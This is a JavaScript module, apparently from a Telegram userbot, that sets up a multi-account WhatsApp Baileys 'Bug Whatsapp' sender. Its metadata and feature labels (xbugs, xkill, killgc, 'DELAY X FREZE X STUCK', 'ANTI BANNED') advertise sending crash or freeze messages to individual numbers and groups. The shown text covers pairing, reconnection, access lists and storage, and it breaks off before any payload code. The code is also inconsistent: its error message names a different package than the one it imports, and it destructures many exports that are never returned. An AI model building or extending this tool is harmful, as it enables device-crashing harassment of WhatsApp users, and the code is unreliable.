import fs from 'node:fs'
import path from 'node:path'
import { createRichPayload, deleteRichPayload } from '../core/rich-bridge.js'

export const meta = {
  title: 'Bug Whatsapp',
  description: 'WhatsApp multi-sender Baileys: pairing, auto reconnect, auto pilih sender online, dan bisa bug nomer & group.',
  usage: '{prefix}addsender <nomor_wa>',
  category: 'WhatsApp',
  emoji: 'sender',
  aliases: []
}

const DATA_ROOT = path.resolve(process.cwd(), 'data', 'wa-sender')
const SESSION_ROOT = path.join(DATA_ROOT, 'sessions')
const DEVICE_FILE = path.join(DATA_ROOT, 'devices.json')
const ACCESS_FILE = path.join(DATA_ROOT, 'access.json')
const RUNTIME_KEY = Symbol.for('celine.wa.sender.runtime.v1')
const MODULE_INSTANCE = Symbol('celine.wa.sender.module.instance')

const DEFAULT_COUNTRY_CODE = String(process.env.WA_DEFAULT_COUNTRY_CODE || '62')
  .replace(/\D/g, '') || '62'
const CUSTOM_PAIR_CODE = String(process.env.WA_CUSTOM_PAIR_CODE || 'MEYYMELL')
  .replace(/[^a-z0-9]/gi, '')
  .slice(0, 8)
  .toUpperCase()
const RECONNECT_BASE_MS = Math.max(1500, Number(process.env.WA_RECONNECT_BASE_MS || 3000))
const RECONNECT_MAX_MS = Math.max(RECONNECT_BASE_MS, Number(process.env.WA_RECONNECT_MAX_MS || 30000))
const PAIRING_RETRIES = Math.max(2, Math.min(10, Number(process.env.WA_PAIRING_RETRIES || 6)))
const PAIRING_TIMEOUT_MS = Math.max(60_000, Number(process.env.WA_PAIRING_TIMEOUT_MS || 5 * 60_000))

const MAX_DELIVERY_ATTEMPTS = Math.max(
  1,
  Math.min(10, Number(process.env.WA_SEND_MAX_ATTEMPTS || 10))
)

const PROCESS_IMAGE_URL = 'https://files.catbox.moe/pkh5ps.jpg'
const DONE_IMAGE_URL = 'https://files.catbox.moe/84sko0.jpg'
const RICH_IMAGE_TIMEOUT_MS = 20_000

// ============================================================
// TEXT MODE & TYPE PER COMMAND — EDIT BAGIAN INI SAJA
// ============================================================
const FEATURE_LABELS = Object.freeze({
  xbugs: {
    mode: 'SENDER ANTI BANNED 100%',
    type: 'INVISIBLE DELAY ANDRO'
  },
  xkill: {
    mode: 'SENDER ANTI BANNED 100%',
    type: 'INVISIBLE DELAY ANDRO'
  },
  qexon: {
    mode: 'JANGAN PAKEK GADA FUNC',
    type: 'JANGAN PAKEK GADA FUNC'
  },
  killgc: {
    mode: 'SENDER ANTI BANNED 90%',
    type: 'DELAY X FREZE X STUCK'
  }
})

const PREM = Object.freeze({
  title: '6258291392116691626',
  process: '6035353718684129368',
  target: '5256131095094652290',
  sender: '5474141032289441762',
  status: '5805523262691611326',
  offline: '4956395910306202687',
  online: '5416081784641168838',
  retry: '5350830008665400761',
  info: '5211102980085932649',
  copy: '5425077563577890102',
  pair: '6097933166008341599',
  success: '5348425153397160578',
  list: '5190500356974472463',
  device: '5424942942122964312',
  wait: '5190789872129962198',
  gift: '5280933624990955096'
})

function pe(ctx, key, fallbackKey = 'info') {
  const id = PREM[key] || PREM[fallbackKey]
  return ctx?.rich?.emoji ? ctx.rich.emoji(id) : '✨'
}

function ensureDirs() {
  fs.mkdirSync(SESSION_ROOT, { recursive: true })
  if (!fs.existsSync(DEVICE_FILE)) {
    atomicWriteJson(DEVICE_FILE, { version: 1, devices: {} })
  }
  if (!fs.existsSync(ACCESS_FILE)) {
    atomicWriteJson(ACCESS_FILE, { version: 1, owners: {}, groups: {} })
  }
}

function atomicWriteJson(file, value) {
  fs.mkdirSync(path.dirname(file), { recursive: true })
  const tmp = `${file}.${process.pid}.${Date.now()}.tmp`
  fs.writeFileSync(tmp, JSON.stringify(value, null, 2), { encoding: 'utf8', mode: 0o600 })
  fs.renameSync(tmp, file)
  try { fs.chmodSync(file, 0o600) } catch {}
}

function readStore() {
  ensureDirs()
  try {
    const raw = JSON.parse(fs.readFileSync(DEVICE_FILE, 'utf8'))
    return {
      version: 1,
      devices: raw?.devices && typeof raw.devices === 'object' ? raw.devices : {}
    }
  } catch {
    return { version: 1, devices: {} }
  }
}

function writeStore(store) {
  const normalized = {
    version: 1,
    updatedAt: new Date().toISOString(),
    devices: store?.devices && typeof store.devices === 'object' ? store.devices : {}
  }
  atomicWriteJson(DEVICE_FILE, normalized)
  return normalized
}

function readAccessStore() {
  ensureDirs()
  try {
    const raw = JSON.parse(fs.readFileSync(ACCESS_FILE, 'utf8'))
    return {
      version: 1,
      owners: raw?.owners && typeof raw.owners === 'object' ? raw.owners : {},
      groups: raw?.groups && typeof raw.groups === 'object' ? raw.groups : {}
    }
  } catch {
    return { version: 1, owners: {}, groups: {} }
  }
}

function writeAccessStore(store) {
  const normalized = {
    version: 1,
    updatedAt: new Date().toISOString(),
    owners: store?.owners && typeof store.owners === 'object' ? store.owners : {},
    groups: store?.groups && typeof store.groups === 'object' ? store.groups : {}
  }
  atomicWriteJson(ACCESS_FILE, normalized)
  return normalized
}

function telegramId(value) {
  if (value == null) return 0
  try {
    const raw = typeof value === 'object' && value?.value != null
      ? value.value
      : value
    const clean = String(raw).replace(/[^0-9-]/g, '')
    const id = Number(clean)
    return Number.isSafeInteger(id) && id > 0 ? id : 0
  } catch {
    return 0
  }
}

function senderIdFromMessage(message) {
  if (!message) return 0
  const candidates = [
    message.senderId,
    message.sender?.id,
    message.fromId?.userId
  ]
  for (const value of candidates) {
    const id = telegramId(value)
    if (id) return id
  }
  return 0
}

function requesterIdFrom(ctx = {}) {
  const direct = [
    ctx?.sender?.id,
    ctx?.senderId,
    ctx?.msg?.senderId,
    ctx?.msg?.sender?.id,
    ctx?.msg?.fromId?.userId
  ]
  for (const value of direct) {
    const id = telegramId(value)
    if (id) return id
  }

  // Pesan outgoing milik akun userbot = owner session.
  if (ctx?.msg?.out === true) return ownerIdFrom(ctx)
  return 0
}

function isOwnerRequester(ctx = {}) {
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return false
  if (ctx?.msg?.out === true) return true
  return requesterIdFrom(ctx) === ownerId
}

function ownerAccessRows(ownerId) {
  const store = readAccessStore()
  const rows = store.owners?.[String(Number(ownerId))]
  return rows && typeof rows === 'object' ? rows : {}
}

function hasWaAccess(ctx = {}) {
  if (isOwnerRequester(ctx)) return true

  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return false

  // Akses group dicek lebih dulu. Untuk group yang sudah di-add, semua member
  // boleh memakai fitur WASender walaupun object sender belum ter-hydrate penuh.
  if (isCurrentGroupAllowed(ctx)) return true

  // Akses personal dari addakses tetap membutuhkan ID user pengirim.
  const requesterId = requesterIdFrom(ctx)
  if (!requesterId) return false
  if (ownerAccessRows(ownerId)?.[String(requesterId)]) return true

  return false
}

function saveWaAccess(ownerId, user) {
  const store = readAccessStore()
  const ownerKey = String(Number(ownerId))
  if (!store.owners[ownerKey] || typeof store.owners[ownerKey] !== 'object') {
    store.owners[ownerKey] = {}
  }

  const id = telegramId(user?.id)
  if (!id) throw new Error('USER_ID_TIDAK_VALID')

  store.owners[ownerKey][String(id)] = {
    id,
    username: String(user?.username || '').replace(/^@/, ''),
    firstName: String(user?.firstName || user?.first_name || ''),
    addedAt: new Date().toISOString()
  }
  writeAccessStore(store)
  return store.owners[ownerKey][String(id)]
}

function deleteWaAccess(ownerId, userId) {
  const store = readAccessStore()
  const ownerKey = String(Number(ownerId))
  const id = telegramId(userId)
  if (!id || !store.owners?.[ownerKey]?.[String(id)]) return false
  delete store.owners[ownerKey][String(id)]
  writeAccessStore(store)
  return true
}

async function resolveReplyAccessTarget(ctx = {}) {
  // ADD AKSES: target WAJIB berasal dari pesan yang direply.
  // Project ini memakai mtcute, jadi client.getReplyTo(msg) diprioritaskan.
  try {
    let replied = null

    if (ctx?.client?.getReplyTo && ctx?.msg) {
      try { replied = await ctx.client.getReplyTo(ctx.msg) } catch {}
    }

    // Fallback kompatibilitas bila runtime lain menyediakan helper di message.
    if (!replied && ctx?.msg?.getReplyMessage && (ctx.msg.replyToMsgId || ctx.msg.replyTo)) {
      try { replied = await ctx.msg.getReplyMessage() } catch {}
    }

    if (!replied) return null

    let entity = replied?.sender || null
    if ((!entity?.id) && typeof replied?.getCompleteSender === 'function') {
      try { entity = await replied.getCompleteSender() } catch {}
    }

    const id = telegramId(entity?.id) || senderIdFromMessage(replied)
    if (!id) return null

    return {
      id,
      username: String(entity?.username || replied?.sender?.username || ''),
      firstName: String(
        entity?.firstName || entity?.first_name ||
        replied?.sender?.firstName || replied?.sender?.first_name || ''
      )
    }
  } catch {
    return null
  }
}

async function resolveAccessTarget(ctx = {}) {
  // Prioritas 1: reply pesan (mtcute + fallback legacy).
  try {
    const repliedTarget = await resolveReplyAccessTarget(ctx)
    if (repliedTarget?.id) return repliedTarget
  } catch {}

  // Prioritas 2: @username / numeric ID pada argumen.
  const raw = String(ctx?.rawArgs || '').trim()
  if (!raw) return null
  const token = raw.split(/\s+/)[0]

  if (/^\d+$/.test(token)) {
    const id = telegramId(token)
    if (!id) return null
    let entity = null
    if (ctx?.client?.getEntity) {
      try { entity = await ctx.client.getEntity(id) } catch {}
    }
    return {
      id,
      username: String(entity?.username || ''),
      firstName: String(entity?.firstName || entity?.first_name || '')
    }
  }

  if (/^@[A-Za-z0-9_]{3,}$/.test(token) && ctx?.client?.getEntity) {
    try {
      const entity = await ctx.client.getEntity(token)
      const id = telegramId(entity?.id)
      if (!id) return null
      return {
        id,
        username: String(entity?.username || token.slice(1)),
        firstName: String(entity?.firstName || entity?.first_name || '')
      }
    } catch {
      return null
    }
  }

  return null
}

function telegramPeerNumber(value) {
  if (value == null) return ''
  try {
    const raw = typeof value === 'object' && value?.value != null ? value.value : value
    return String(raw).replace(/[^0-9]/g, '')
  } catch {
    return ''
  }
}

function groupRefFromEntity(entity = null) {
  if (!entity) return null

  const className = String(entity?.className || entity?.constructor?.name || '').toLowerCase()
  const id = telegramPeerNumber(entity?.id)
  if (!id) return null

  const isChannel = className.includes('channel') || entity?.megagroup === true || entity?.broadcast === true
  const isBasicChat = className === 'chat' || className.includes('chat')

  // Channel broadcast biasa tidak dianggap group. Supergroup/megagroup boleh.
  if (isChannel) {
    if (entity?.broadcast === true && entity?.megagroup !== true) return null
    return {
      key: `channel:${id}`,
      type: 'channel',
      rawId: id,
      displayId: `-100${id}`,
      title: String(entity?.title || entity?.username || `Group ${id}`),
      username: String(entity?.username || '').replace(/^@/, '')
    }
  }

  if (isBasicChat) {
    return {
      key: `chat:${id}`,
      type: 'chat',
      rawId: id,
      displayId: `-${id}`,
      title: String(entity?.title || `Group ${id}`),
      username: ''
    }
  }

  return null
}

function currentGroupRef(ctx = {}) {
  // Runtime utama project ini adalah mtcute. Sumber paling akurat adalah msg.chat.
  const chat = ctx?.msg?.chat || ctx?.chat || null
  const chatType = String(chat?.chatType || chat?.type || '').toLowerCase()
  const rawType = String(chat?.raw?._ || '').toLowerCase()

  const isGroup = Boolean(
    chat?.isGroup === true ||
    ['group', 'supergroup', 'gigagroup'].includes(chatType) ||
    rawType === 'chat' ||
    (rawType === 'channel' && chat?.raw?.megagroup === true)
  )

  if (isGroup && chat?.id != null) {
    const raw = typeof chat.id === 'object' && chat.id?.value != null ? chat.id.value : chat.id
    const id = String(raw).trim()
    if (id && /^-?\d+$/.test(id)) {
      return {
        // Gunakan ID chat mtcute sebagai key canonical. Nilainya stabil untuk chat yang sama.
        key: `mtcute:${id}`,
        type: chatType || (rawType === 'channel' ? 'supergroup' : 'group'),
        rawId: id.replace(/^-/, ''),
        displayId: id,
        title: String(chat?.title || chat?.displayName || `Group ${id}`),
        username: String(chat?.username || '').replace(/^@/, ''),
        legacyKeys: []
      }
    }
  }

  // Fallback legacy peer object bila tersedia.
  const peer = ctx?.msg?.peerId || ctx?.msg?.peer || null

  const channelId = telegramPeerNumber(peer?.channelId)
  if (channelId) {
    return {
      key: `channel:${channelId}`,
      type: 'channel',
      rawId: channelId,
      displayId: `-100${channelId}`,
      title: String(chat?.title || `Group ${channelId}`),
      username: String(chat?.username || '').replace(/^@/, ''),
      legacyKeys: [`mtcute:-100${channelId}`]
    }
  }

  const chatId = telegramPeerNumber(peer?.chatId)
  if (chatId) {
    return {
      key: `chat:${chatId}`,
      type: 'chat',
      rawId: chatId,
      displayId: `-${chatId}`,
      title: String(chat?.title || `Group ${chatId}`),
      username: '',
      legacyKeys: [`mtcute:-${chatId}`]
    }
  }

  return null
}

function ownerGroupRows(ownerId) {
  const store = readAccessStore()
  const rows = store.groups?.[String(Number(ownerId))]
  return rows && typeof rows === 'object' ? rows : {}
}

function isCurrentGroupAllowed(ctx = {}) {
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return false

  const group = currentGroupRef(ctx)
  if (!group?.key) return false

  const rows = ownerGroupRows(ownerId)
  if (rows?.[group.key]) return true

  // Kompatibel dengan data access.json versi lama (channel:/chat:).
  const display = String(group.displayId || '')
  if (/^-100\d+$/.test(display)) {
    const raw = display.slice(4)
    if (rows?.[`channel:${raw}`]) return true
  }
  if (/^-\d+$/.test(display) && !display.startsWith('-100')) {
    const raw = display.slice(1)
    if (rows?.[`chat:${raw}`]) return true
  }

  for (const key of Array.isArray(group.legacyKeys) ? group.legacyKeys : []) {
    if (rows?.[key]) return true
  }

  return false
}

function saveWaGroupAccess(ownerId, group) {
  const store = readAccessStore()
  const ownerKey = String(Number(ownerId))
  if (!store.groups[ownerKey] || typeof store.groups[ownerKey] !== 'object') {
    store.groups[ownerKey] = {}
  }

  if (!group?.key) throw new Error('GROUP_TIDAK_VALID')

  store.groups[ownerKey][group.key] = {
    key: group.key,
    type: String(group.type || ''),
    rawId: String(group.rawId || ''),
    displayId: String(group.displayId || ''),
    title: String(group.title || ''),
    username: String(group.username || '').replace(/^@/, ''),
    addedAt: new Date().toISOString()
  }

  writeAccessStore(store)
  return store.groups[ownerKey][group.key]
}

function deleteWaGroupAccess(ownerId, groupKey) {
  const store = readAccessStore()
  const ownerKey = String(Number(ownerId))
  const key = String(groupKey || '')
  if (!key || !store.groups?.[ownerKey]?.[key]) return false
  delete store.groups[ownerKey][key]
  writeAccessStore(store)
  return true
}

async function resolveCurrentGroupOnly(ctx = {}) {
  // ADD GROUP: wajib dari group tempat command diketik.
  // mtcute sudah menyediakan msg.chat, jadi jangan bergantung pada getChat/getEntity GramJS.
  const direct = currentGroupRef(ctx)
  if (direct?.key) return direct

  try {
    const chatId = ctx?.msg?.chat?.id
    if (ctx?.client?.getChat && chatId != null) {
      const entity = await ctx.client.getChat(chatId)
      const resolved = currentGroupRef({ ...ctx, chat: entity, msg: { ...ctx.msg, chat: entity } })
      if (resolved?.key) return resolved
    }
  } catch {}

  return null
}

async function resolveGroupTarget(ctx = {}) {
  const raw = String(ctx?.rawArgs || '').trim()

  // Tanpa argumen: gunakan group tempat command dikirim.
  if (!raw) {
    try {
      if (ctx?.msg?.getChat) {
        const entity = await ctx.msg.getChat()
        const resolved = groupRefFromEntity(entity)
        if (resolved) return resolved
      }
    } catch {}
    return currentGroupRef(ctx)
  }

  const token = raw.split(/\s+/)[0]

  // Coba resolve lewat GramJS agar @username / ID / link public tetap akurat.
  if (ctx?.client?.getEntity) {
    try {
      const entity = await ctx.client.getEntity(token)
      const resolved = groupRefFromEntity(entity)
      if (resolved) return resolved
    } catch {}
  }

  // Fallback numeric Telegram dialog ID.
  if (/^-100\d+$/.test(token)) {
    const id = token.slice(4)
    return {
      key: `channel:${id}`,
      type: 'channel',
      rawId: id,
      displayId: token,
      title: `Group ${token}`,
      username: ''
    }
  }

  if (/^-\d+$/.test(token)) {
    const id = token.slice(1)
    return {
      key: `chat:${id}`,
      type: 'chat',
      rawId: id,
      displayId: token,
      title: `Group ${token}`,
      username: ''
    }
  }

  return null
}

function runtime() {
  let value = globalThis[RUNTIME_KEY]

  if (!value || typeof value !== 'object') value = {}

  if (!(value.sockets instanceof Map)) value.sockets = new Map()
  if (!(value.starts instanceof Map)) value.starts = new Map()
  if (!(value.reconnectTimers instanceof Map)) value.reconnectTimers = new Map()
  if (!(value.reconnectAttempts instanceof Map)) value.reconnectAttempts = new Map()
  if (!(value.pairingTimers instanceof Map)) value.pairingTimers = new Map()
  if (!(value.roundRobinCursor instanceof Map)) value.roundRobinCursor = new Map()
  if (!(value.targetLocks instanceof Set)) value.targetLocks = new Set()
  if (!(value.jobGeneration instanceof Map)) value.jobGeneration = new Map()

  if (typeof value.bootstrapped !== 'boolean') value.bootstrapped = false
  if (!('baileys' in value)) value.baileys = null

  globalThis[RUNTIME_KEY] = value
  return value
}

function deviceKey(ownerId, phone) {
  return `${Number(ownerId)}:${String(phone)}`
}

function sessionDir(ownerId, phone) {
  return path.join(SESSION_ROOT, String(Number(ownerId)), String(phone))
}

function esc(value = '') {
  return String(value)
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
}

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, Math.max(0, Number(ms) || 0)))
}

function normalizePhone(input = '') {
  let raw = String(input ?? '').trim()
  if (!raw) return ''

  let digits = raw.replace(/\D/g, '')

  if (!digits) return ''

  if (digits.startsWith('0')) {
    digits = `${DEFAULT_COUNTRY_CODE}${digits.slice(1)}`
  }

  if (digits.length < 7 || digits.length > 15) return ''

  return digits
}

function formatPairingCode(code = '') {
  const clean = String(code || '').replace(/\s+/g, '').trim()
  return clean.match(/.{1,4}/g)?.join('-') || clean
}

function getDisconnectCode(lastDisconnect) {
  const err = lastDisconnect?.error
  return Number(
    err?.output?.statusCode ??
    err?.statusCode ??
    err?.data?.statusCode ??
    err?.cause?.output?.statusCode ??
    err?.cause?.statusCode ??
    0
  )
}

function updateDevice(ownerId, phone, patch = {}) {
  const store = readStore()
  const key = deviceKey(ownerId, phone)
  const current = store.devices[key] || {
    ownerId: Number(ownerId),
    phone: String(phone),
    sessionDir: sessionDir(ownerId, phone),
    createdAt: new Date().toISOString()
  }

  store.devices[key] = {
    ...current,
    ...patch,
    ownerId: Number(ownerId),
    phone: String(phone),
    sessionDir: sessionDir(ownerId, phone),
    updatedAt: new Date().toISOString()
  }

  writeStore(store)
  return store.devices[key]
}

function removeDevice(ownerId, phone) {
  const store = readStore()
  const key = deviceKey(ownerId, phone)
  const existed = Boolean(store.devices[key])
  delete store.devices[key]
  writeStore(store)
  return existed
}

function findDevice(ownerId, phone) {
  return readStore().devices[deviceKey(ownerId, phone)] || null
}

function ownerDevices(ownerId) {
  const id = Number(ownerId)
  return Object.values(readStore().devices)
    .filter((row) => Number(row?.ownerId) === id)
    .sort((a, b) => String(a.phone).localeCompare(String(b.phone)))
}

function findPhoneGlobally(phone) {
  return Object.values(readStore().devices)
    .find((row) => String(row?.phone) === String(phone)) || null
}

async function loadBaileys() {
  const rt = runtime()
  if (rt.baileys) return rt.baileys

  try {
    const mod = await import('@monze1239/baileys')
    rt.baileys = {
      makeWASocket: mod.default,
      useMultiFileAuthState: mod.useMultiFileAuthState,
      fetchLatestBaileysVersion: mod.fetchLatestBaileysVersion,
      DisconnectReason: mod.DisconnectReason,
      Browsers: mod.Browsers
    }
    return rt.baileys
  } catch (error) {
    const err = new Error(
      'BAILEYS_BELUM_TERINSTALL. Tambahkan @kxafunc/xbails ke package.json.'
    )
    err.cause = error
    throw err
  }
}

const silentLogger = {
  level: 'silent',
  trace() {},
  debug() {},
  info() {},
  warn() {},
  error() {},
  fatal() {},
  child() { return this }
}

function clearReconnect(key) {
  const rt = runtime()
  const timer = rt.reconnectTimers.get(key)
  if (timer) clearTimeout(timer)
  rt.reconnectTimers.delete(key)
}

function clearPairingTimeout(key) {
  const rt = runtime()
  const timer = rt.pairingTimers.get(key)
  if (timer) clearTimeout(timer)
  rt.pairingTimers.delete(key)
}

async function destroySocketRow(row, {
  logout = false,
  reason = 'SENDER_CLOSED'
} = {}) {
  if (!row?.sock) return false

  const sock = row.sock
  row.closeHandled = true
  row.state = 'close'
  row.notifyConnected = null

  // Penting: lepas SEMUA listener dulu supaya closure Baileys/module lama
  // tidak menahan auth state, websocket, buffer, dan seluruh module di RAM.
  try { sock.ev?.removeAllListeners?.() } catch {}

  if (logout) {
    try { await sock.logout?.() } catch {}
  }

  try { sock.ws?.close?.() } catch {}
  try { sock.end?.(new Error(reason)) } catch {}

  // Putus referensi besar dari runtime row agar GC bisa membebaskan socket lama.
  if (row.sock === sock) row.sock = null
  return true
}

async function closeSocket(key, {
  logout = false,
  expectedRow = null,
  expectedSock = null,
  reason = 'SENDER_CLOSED'
} = {}) {
  const rt = runtime()
  const row = rt.sockets.get(key)

  // Kalau tidak ada socket, timer tetap harus dibersihkan.
  if (!row) {
    clearReconnect(key)
    clearPairingTimeout(key)
    return false
  }

  // Anti-race: close event/socket lama tidak boleh menghapus socket baru
  // yang kebetulan memakai owner+nomor yang sama.
  if (expectedRow && row !== expectedRow) return false
  if (expectedSock && row.sock !== expectedSock) return false

  clearReconnect(key)
  clearPairingTimeout(key)

  if (rt.sockets.get(key) === row) {
    rt.sockets.delete(key)
  }

  return destroySocketRow(row, { logout, reason })
}

function schedulePairingTimeout(ownerId, phone, runtimeRow) {
  const rt = runtime()
  const key = deviceKey(ownerId, phone)

  clearPairingTimeout(key)

  const timer = setTimeout(() => {
    rt.pairingTimers.delete(key)

    const current = rt.sockets.get(key)
    if (current !== runtimeRow || runtimeRow?.state === 'open') return

    updateDevice(ownerId, phone, {
      active: false,
      status: 'pairing_timeout',
      lastError: 'PAIRING_TIMEOUT'
    })

    closeSocket(key, {
      expectedRow: runtimeRow,
      reason: 'PAIRING_TIMEOUT'
    }).catch(() => {})

    console.warn(
      `[WA SENDER PAIRING TIMEOUT] owner=${ownerId} phone=${phone} • socket dibersihkan`
    )
  }, PAIRING_TIMEOUT_MS)

  timer.unref?.()
  rt.pairingTimers.set(key, timer)
  return timer
}

function scheduleReconnect(entry, reason = 'connection-close') {
  const rt = runtime()
  const key = deviceKey(entry.ownerId, entry.phone)

  // Hanya boleh ada satu timer reconnect untuk sender yang sama.
  if (rt.reconnectTimers.has(key)) return false

  // Maksimal 1 kali percobaan reconnect dalam satu episode disconnect.
  // Counter baru di-reset ketika koneksi benar-benar OPEN lagi.
  const attempted = Math.max(0, Number(rt.reconnectAttempts.get(key) || 0))
  if (attempted >= 1) {
    console.warn(
      `[WA SENDER RECONNECT STOP] owner=${entry.ownerId} phone=${entry.phone} ` +
      `reason=${reason} • sudah mencoba 1x, menunggu start/manual connect berikutnya`
    )
    return false
  }

  rt.reconnectAttempts.set(key, 1)
  const delay = RECONNECT_BASE_MS

  console.log(
    `[WA SENDER RECONNECT] owner=${entry.ownerId} phone=${entry.phone} ` +
    `attempt=1/1 delay=${delay} reason=${reason}`
  )

  const timer = setTimeout(() => {
    rt.reconnectTimers.delete(key)

    startDevice(entry, { reason: 'reconnect-1-of-1' }).catch((error) => {
      // Jangan schedule lagi di sini. Satu percobaan saja.
      console.warn(
        `[WA SENDER RECONNECT FAIL] owner=${entry.ownerId} phone=${entry.phone} ` +
        `attempt=1/1 • STOP: ${String(error?.message || error)}`
      )
    })
  }, delay)

  timer.unref?.()
  rt.reconnectTimers.set(key, timer)
  return true
}

async function startDevice(entry, {
  reason = 'manual',
  notifyConnected = null,
  forceNew = false
} = {}) {
  const rt = runtime()
  const ownerId = Number(entry?.ownerId || 0)
  const moduleInstance = rt.moduleInstance || MODULE_INSTANCE
  const phone = normalizePhone(entry?.phone || '')
  if (!ownerId || !phone) throw new Error('SENDER_DATA_INVALID')

  const key = deviceKey(ownerId, phone)
  if (rt.starts.has(key)) return rt.starts.get(key)

  const job = (async () => {
    const {
      makeWASocket,
      useMultiFileAuthState,
  downloadContentFromMessage,
  emitGroupParticipantsUpdate,
  emitGroupUpdate,
  generateWAMessageContent,
  generateWAMessage,
  makeInMemoryStore,
  prepareWAMessageMedia,
  generateWAMessageFromContent,
  MediaType,
  areJidsSameUser,
  WAMessageStatus,
  downloadAndSaveMediaMessage,
  AuthenticationState,
  GroupMetadata,
  initInMemoryKeyStore,
  getContentType,
  MiscMessageGenerationOptions,
  useSingleFileAuthState,
  BufferJSON,
  WAMessageProto,
  MessageOptions,
  WAFlag,
  WANode,
  WAMetric,
  ChatModification,
  MessageTypeProto,
  WALocationMessage,
  ReconnectMode,
  WAContextInfo,
  proto,
  WAGroupMetadata,
  ProxyAgent,
  waChatKey,
  MimetypeMap,
  MediaPathMap,
  WAContactMessage,
  WAContactsArrayMessage,
  WAGroupInviteMessage,
  WATextMessage,
  WAMessageContent,
  WAMessage,
  BaileysError,
  WA_MESSAGE_STATUS_TYPE,
  MediaConnInfo,
  URL_REGEX,
  WAUrlInfo,
  WA_DEFAULT_EPHEMERAL,
  WAMediaUpload,
  jidDecode,
  mentionedJid,
  processTime,
  Browser,
  MessageType,
  Presence,
  WA_MESSAGE_STUB_TYPES,
  Mimetype,
  relayWAMessage,
  Browsers,
  GroupSettingChange,
  DisconnectReason,
  WASocket,
  getStream,
  WAProto,
  isBaileys,
  AnyMessageContent,
  fetchLatestBaileysVersion,
  templateMessage,
  generateMessageTag,
  timestamp,
  InteractiveMessage,
  Header
    } = await loadBaileys()

    ensureDirs()
    const dir = sessionDir(ownerId, phone)
    fs.mkdirSync(dir, { recursive: true })

    if (forceNew) {
      await closeSocket(key).catch(() => {})
    } else {
      const current = rt.sockets.get(key)
      if (current?.state === 'open' && current?.sock) return current
      if (current?.sock) await closeSocket(key).catch(() => {})
    }

    updateDevice(ownerId, phone, {
      active: true,
      status: 'connecting',
      lastStartReason: reason,
      lastError: ''
    })

    const { state, saveCreds } = await useMultiFileAuthState(dir)
    const versionInfo = await fetchLatestBaileysVersion().catch(() => ({ version: undefined }))

    if (rt.moduleInstance && rt.moduleInstance !== moduleInstance) {
      throw new Error('WA_MODULE_RELOADED')
    }

    const sock = makeWASocket({
      ...(Array.isArray(versionInfo?.version) ? { version: versionInfo.version } : {}),
      auth: state,
      logger: silentLogger,
      blockAutoJoinGroups: false,
      browser: Browsers?.ubuntu
        ? Browsers.ubuntu('Chrome')
        : ['Ubuntu', 'Chrome', '120.0.0'],
      keepAliveIntervalMs: 30_000,
      connectTimeoutMs: 45_000,
      defaultQueryTimeoutMs: 45_000,
      syncFullHistory: false,
      markOnlineOnConnect: false,
      generateHighQualityLinkPreview: false
    })

    // Kalau module keburu hot-reload saat startDevice sedang await I/O,
    // socket yang baru tercipta tidak boleh menjadi zombie dari module lama.
    if (rt.moduleInstance && rt.moduleInstance !== moduleInstance) {
      try { sock.ev?.removeAllListeners?.() } catch {}
      try { sock.ws?.close?.() } catch {}
      try { sock.end?.(new Error('WA_MODULE_RELOADED')) } catch {}
      throw new Error('WA_MODULE_RELOADED')
    }

    const runtimeRow = {
      ownerId,
      phone,
      sock,
      state: 'connecting',
      connectedAt: null,
      notifyConnected,
      closeHandled: false
    }
    rt.sockets.set(key, runtimeRow)

    sock.ev.on('creds.update', async () => {
      try {
        await saveCreds()
        if (state?.creds?.registered) {
          updateDevice(ownerId, phone, { paired: true })
        }
      } catch (error) {
        console.warn(`[WA CREDS SAVE FAIL] owner=${ownerId} phone=${phone}: ${error?.message || error}`)
      }
    })

    sock.ev.on('connection.update', async (update = {}) => {
      const connection = String(update?.connection || '')

      // Event dari socket generasi lama tidak boleh mengubah status / menghapus
      // socket baru. Ini sering terjadi saat forceNew/reconnect berdekatan.
      const mappedRow = rt.sockets.get(key)
      if (mappedRow && mappedRow !== runtimeRow) {
        if (connection === 'close') {
          await destroySocketRow(runtimeRow, {
            reason: 'STALE_SOCKET_CLOSED'
          }).catch(() => {})
        }
        return
      }

      if (connection === 'connecting') {
        runtimeRow.state = 'connecting'
        updateDevice(ownerId, phone, { status: 'connecting' })
        return
      }

      if (connection === 'open') {
        runtimeRow.state = 'open'
        runtimeRow.closeHandled = false
        runtimeRow.connectedAt = new Date().toISOString()
        clearReconnect(key)
        clearPairingTimeout(key)
        rt.reconnectAttempts.delete(key)

        updateDevice(ownerId, phone, {
          active: true,
          paired: true,
          status: 'open',
          connectedAt: runtimeRow.connectedAt,
          lastError: ''
        })

        console.log(`[WA SENDER] owner=${ownerId} phone=${phone} CONNECTED`)

        if (typeof runtimeRow.notifyConnected === 'function') {
          const fn = runtimeRow.notifyConnected
          runtimeRow.notifyConnected = null
          Promise.resolve(fn()).catch(() => {})
        }
        return
      }

      if (connection === 'close') {
        // Baileys kadang dapat mengirim update close lebih dari sekali untuk socket yang sama.
        // Tangani sekali saja agar timer reconnect 1x tidak tercancel/terbuat ulang.
        if (runtimeRow.closeHandled) return
        runtimeRow.closeHandled = true
        runtimeRow.state = 'close'
        const code = getDisconnectCode(update?.lastDisconnect)
        const loggedOut = Number(code) === Number(DisconnectReason?.loggedOut)

        updateDevice(ownerId, phone, {
          status: loggedOut ? 'logged_out' : 'disconnected',
          lastDisconnectCode: code || 0,
          lastError: String(update?.lastDisconnect?.error?.message || '')
        })

        // Bersihkan socket yang BARU SAJA close secara penuh. Jangan cuma
        // delete dari Map, karena listener/ws/auth closure bisa tetap menahan RAM.
        if (rt.sockets.get(key) === runtimeRow) {
          rt.sockets.delete(key)
        }
        clearReconnect(key)
        clearPairingTimeout(key)
        await destroySocketRow(runtimeRow, {
          reason: loggedOut ? 'SENDER_LOGGED_OUT' : 'SENDER_DISCONNECTED'
        }).catch(() => {})

        // Logged out/revoked tidak boleh dicoba reconnect otomatis.
        if (loggedOut) {
          rt.reconnectAttempts.delete(key)
          console.warn(`[WA SENDER] owner=${ownerId} phone=${phone} LOGGED_OUT • RECONNECT=SKIP`)
          return
        }

        const fresh = findDevice(ownerId, phone) || entry
        if (fresh?.active === false) {
          rt.reconnectAttempts.delete(key)
          console.warn(`[WA SENDER] owner=${ownerId} phone=${phone} DISCONNECTED • INACTIVE • RECONNECT=SKIP`)
          return
